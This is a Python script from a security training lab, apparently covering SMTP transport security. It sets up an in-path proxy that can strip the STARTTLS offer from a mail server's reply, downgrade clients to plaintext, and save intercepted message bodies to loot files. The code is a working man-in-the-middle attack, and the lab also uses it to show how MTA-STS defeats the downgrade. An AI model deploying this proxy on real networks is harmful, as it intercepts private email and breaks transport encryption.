#!/usr/bin/env python3
"""
In-path SMTP proxy (the attacker's box).

MSPC's default route points at trainee-pc, so its SMTP traffic to
mail.dundermifflin.lab genuinely arrives here first (diverted from the real
:25 to this process's :2525 by the gateway's iptables REDIRECT rule - see
setup-gateway.sh). This is a REAL two-legged proxy, not a fake endpoint: it
opens its own connection to the real mail-dm and relays the SMTP session
between MSPC and mail-dm, so mail-dm genuinely receives and delivers the
message regardless of what the trainee does here.

Toggled by /opt/attacker/starttls-strip.sh:

  * strip OFF (default): mail-dm's real EHLO capability list (including
    STARTTLS) is forwarded to MSPC untouched. When MSPC upgrades, this proxy
    does NOT terminate that TLS session itself - it splices raw bytes
    bidirectionally between MSPC and mail-dm from that point on, so the two
    of them perform a genuine end-to-end TLS handshake THROUGH this box. The
    proxy cannot read anything from that point on - transport encryption
    genuinely defeats it. Nothing is captured to loot in this mode, which is
    the entire point of Level 9's prediction question.
  * strip ON: the "STARTTLS" line is deleted from mail-dm's EHLO reply before
    it reaches MSPC. Seeing no offer, MSPC's opportunistic client falls back
    to a plaintext transaction, which this proxy relays command-by-command
    (still forwarding everything on to mail-dm for real delivery), capturing
    the plaintext DATA body to loot as it passes through:
      * a routine message -> ~/loot/captured-mail.eml (carries STRIP-FLAG)
      * a PGP-encrypted body -> ~/loot/confidential.asc (still ciphertext -
        whether it later DECRYPTS depends only on which key MSPC used, the
        Level 11 lesson)

Every session's outcome is appended to /opt/attacker/relay.log so the Phase-3
defender check (check-delivery.sh) can confirm MTA-STS caused a deferral
(client connected, saw no STARTTLS, and quit without ever sending DATA).
"""

import os
import socket
import threading
from datetime import datetime, timezone

LISTEN = ("0.0.0.0", 2525)

# The only Dunder Mifflin mail server in this lab. Resolved via real DNS
# (trainee-pc sits directly on server-net, so this never needs its own
# gateway) - not hardcoded as an IP, so this keeps working if the lab's
# addressing ever changes.
UPSTREAM_HOST = "mail.dundermifflin.lab"
UPSTREAM_PORT = 25

STRIP_FLAG_FILE = "/opt/attacker/state/strip"          # exists => stripping
LOOT_DIR = "/home/user/loot"
CAPTURE = os.path.join(LOOT_DIR, "captured-mail.eml")
CONFIDENTIAL = os.path.join(LOOT_DIR, "confidential.asc")
RELAY_LOG = "/opt/attacker/relay.log"


def stripping():
    return os.path.exists(STRIP_FLAG_FILE)


def log(msg):
    stamp = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S")
    try:
        with open(RELAY_LOG, "a") as fh:
            fh.write(f"{stamp} {msg}\n")
    except Exception:
        pass


def save_message(raw):
    """Route a captured plaintext message to the right loot file."""
    os.makedirs(LOOT_DIR, exist_ok=True)
    if "BEGIN PGP MESSAGE" in raw:
        start = raw.find("-----BEGIN PGP MESSAGE-----")
        end = raw.find("-----END PGP MESSAGE-----")
        block = raw[start:end + len("-----END PGP MESSAGE-----")] if start != -1 and end != -1 else raw
        with open(CONFIDENTIAL, "w") as fh:
            fh.write(block + "\n")
        _chown_user(CONFIDENTIAL)
        return "confidential"
    else:
        with open(CAPTURE, "w") as fh:
            fh.write(raw)
        _chown_user(CAPTURE)
        return "routine-captured"


def _chown_user(path):
    try:
        import pwd
        u = pwd.getpwnam("user")
        os.chown(path, u.pw_uid, u.pw_gid)
    except Exception:
        pass


class LineReader:
    """Minimal buffered line reader over a raw socket. Kept deliberately
    simple (and its own class, not socket.makefile()) so that any bytes it
    has already read past a line boundary can be reclaimed with
    take_buffered() before handing the raw socket off to the blind byte-pipe
    used once a TLS upgrade happens - makefile()'s internal read-ahead buffer
    would otherwise silently swallow the start of the TLS handshake."""

    def __init__(self, sock):
        self.sock = sock
        self.buf = b""

    def readline(self):
        while b"\n" not in self.buf:
            chunk = self.sock.recv(4096)
            if not chunk:
                line, self.buf = self.buf, b""
                return line
            self.buf += chunk
        line, _, self.buf = self.buf.partition(b"\n")
        return line + b"\n"

    def take_buffered(self):
        leftover, self.buf = self.buf, b""
        return leftover


def read_reply(reader):
    """Read one (possibly multiline) SMTP reply: lines share a 3-digit code;
    all but the last are joined to it with '-', the last with ' '."""
    lines = []
    while True:
        line = reader.readline()
        if not line:
            break
        lines.append(line)
        if len(line) < 4 or line[3:4] == b" ":
            break
    return lines


def strip_starttls(reply_lines):
    """Remove a STARTTLS capability line from an EHLO reply, fixing up the
    final line's '-'/' ' separator if STARTTLS was the last one."""
    kept = []
    for line in reply_lines:
        body = line[4:].rstrip(b"\r\n") if len(line) >= 4 else b""
        if body.strip().upper() == b"STARTTLS":
            continue
        kept.append(line)
    if not kept:
        return kept
    for i, line in enumerate(kept):
        code = line[:3]
        body = line[4:] if len(line) >= 4 else b"\r\n"
        sep = b" " if i == len(kept) - 1 else b"-"
        kept[i] = code + sep + body
    return kept


def pipe(src, dst, done):
    try:
        while True:
            data = src.recv(4096)
            if not data:
                break
            dst.sendall(data)
    except Exception:
        pass
    finally:
        done.set()
        try:
            dst.shutdown(socket.SHUT_WR)
        except Exception:
            pass


def blind_pipe(client_sock, upstream_sock, client_reader, upstream_reader):
    """From here on this proxy is a dumb byte pipe: MSPC and mail-dm perform
    a real, direct TLS handshake through it. It cannot read any of it."""
    leftover = client_reader.take_buffered()
    if leftover:
        upstream_sock.sendall(leftover)
    leftover = upstream_reader.take_buffered()
    if leftover:
        client_sock.sendall(leftover)

    done_a, done_b = threading.Event(), threading.Event()
    ta = threading.Thread(target=pipe, args=(client_sock, upstream_sock, done_a), daemon=True)
    tb = threading.Thread(target=pipe, args=(upstream_sock, client_sock, done_b), daemon=True)
    ta.start()
    tb.start()
    ta.join()
    tb.join()


def handle(client_sock):
    client_sock.settimeout(60)
    client_reader = LineReader(client_sock)
    got_data = False
    tls = False
    upstream_sock = None
    try:
        upstream_sock = socket.create_connection((UPSTREAM_HOST, UPSTREAM_PORT), timeout=20)
        upstream_sock.settimeout(60)
        upstream_reader = LineReader(upstream_sock)

        # Relay mail-dm's real banner straight through.
        banner = upstream_reader.readline()
        if not banner:
            return
        client_sock.sendall(banner)

        while True:
            line = client_reader.readline()
            if not line:
                break
            cmd = line.strip()
            up = cmd.upper()

            if up.startswith(b"EHLO") or up.startswith(b"HELO"):
                upstream_sock.sendall(line)
                reply = read_reply(upstream_reader)
                if up.startswith(b"EHLO") and stripping():
                    reply = strip_starttls(reply)
                client_sock.sendall(b"".join(reply))

            elif up.startswith(b"STARTTLS"):
                if stripping():
                    client_sock.sendall(b"502 Command not implemented\r\n")
                    continue
                upstream_sock.sendall(line)
                reply = read_reply(upstream_reader)
                client_sock.sendall(b"".join(reply))
                if reply and reply[-1][:3] == b"220":
                    tls = True
                    log("SESSION tls=yes strip=off (blind pipe from here - content not observable)")
                    blind_pipe(client_sock, upstream_sock, client_reader, upstream_reader)
                    return

            elif up.startswith(b"DATA"):
                upstream_sock.sendall(line)
                reply = read_reply(upstream_reader)
                client_sock.sendall(b"".join(reply))
                if not (reply and reply[-1][:1] == b"3"):
                    continue  # upstream refused DATA; nothing to capture
                chunks = []
                while True:
                    dl = client_reader.readline()
                    if not dl:
                        break
                    upstream_sock.sendall(dl)
                    if dl == b".\r\n" or dl.strip() == b".":
                        break
                    chunks.append(dl.decode("utf-8", "replace"))
                raw = "".join(chunks)
                kind = save_message(raw)
                got_data = True
                final = read_reply(upstream_reader)
                client_sock.sendall(b"".join(final))
                log(f"SESSION data=yes tls=no strip=on kind={kind}")

            elif up.startswith(b"QUIT"):
                upstream_sock.sendall(line)
                reply = read_reply(upstream_reader)
                client_sock.sendall(b"".join(reply))
                break

            else:
                # Generic passthrough for MAIL FROM / RCPT TO / RSET / NOOP / etc.
                upstream_sock.sendall(line)
                reply = read_reply(upstream_reader)
                client_sock.sendall(b"".join(reply))
    except Exception as e:
        log(f"SESSION error: {e}")
    finally:
        if not tls and not got_data:
            # Client connected, negotiated, but never sent a message: under
            # strip + MTA-STS enforce this is MSPC refusing to deliver in
            # plaintext (the Level 14 deferral).
            log(f"SESSION data=no tls=no strip={'on' if stripping() else 'off'} (aborted / deferred)")
        try:
            client_sock.close()
        except Exception:
            pass
        if upstream_sock is not None:
            try:
                upstream_sock.close()
            except Exception:
                pass


def main():
    os.makedirs(LOOT_DIR, exist_ok=True)
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(LISTEN)
    srv.listen(20)
    log("relay started")
    while True:
        conn, _ = srv.accept()
        threading.Thread(target=handle, args=(conn,), daemon=True).start()


if __name__ == "__main__":
    main()
